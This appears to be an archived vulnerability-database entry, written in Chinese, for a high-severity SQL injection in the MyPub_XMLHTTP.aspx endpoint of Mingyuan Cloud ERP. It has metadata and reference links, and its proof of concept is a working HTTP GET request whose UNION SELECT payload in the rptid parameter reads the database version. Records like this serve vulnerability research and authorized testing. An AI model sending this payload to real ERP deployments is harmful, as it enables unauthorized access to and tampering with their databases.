---
title: 明源云-ERP MyPub_XMLHTTP.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: 明源云ERP
published: '2025-07-31 14:48:35'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ea6d52bf-6f36-41c5-a073-60cbff758b67
biupoc_url: https://poc.biu.life/ti/zeW-SV3eu6JIweDXaBs5MTv3nIKKidp_EjP47P4fZsDfKXZBsAKHIcYAcvYH1gRCnDpFJRNxgPGga3Pek6VwiMWr3TQkNfWhLrtw
references:
- https://www.wlaqsys.com/archives/12403
- https://www.gm7.org/archives/35715
- https://cn-sec.com/archives/4956748.html
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/668.html
- https://cn-sec.com/archives/1960112.html
- https://www.ddpoc.com/poc/DVB-2023-4937.html
- https://www.cnblogs.com/0day-li/p/19007085
---

# 明源云-ERP MyPub_XMLHTTP.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zeW-SV3eu6JIweDXaBs5MTv3nIKKidp_EjP47P4fZsDfKXZBsAKHIcYAcvYH1gRCnDpFJRNxgPGga3Pek6VwiMWr3TQkNfWhLrtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：明源云ERP
- **收录日期**：2025-07-31 14:48:35
- **PoC 状态**：Public

## 描述

明源云-ERP MyPub_XMLHTTP.aspx 文件存在SQL注入漏洞，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /Sldzkp/DZKP/MyPub_XMLHTTP.aspx/?ywtype=GETPRINTVAL&rptid=1%27+UNION+ALL+SELECT+NULL%2C%40%40version%2CNULL%2CNULL-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_明源云-erp-mypub-xmlhttp-aspx-sql注入漏洞.http`](../../pocs/2025/2025_明源云-erp-mypub-xmlhttp-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ea6d52bf-6f36-41c5-a073-60cbff758b67
- https://www.wlaqsys.com/archives/12403
- https://www.gm7.org/archives/35715
- https://cn-sec.com/archives/4956748.html
- https://github.com/plbplbp/loudong001/blob/main/%E6%98%8E%E6%BA%90%E4%BA%91/%E6%98%8E%E6%BA%90%E4%BA%91ERP%E6%8E%A5%E5%8F%A3VisitorWeb_XMLHTTP.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.yingjikeji.cn/sys-nd/668.html
- https://cn-sec.com/archives/1960112.html
- https://www.ddpoc.com/poc/DVB-2023-4937.html
- https://www.cnblogs.com/0day-li/p/19007085
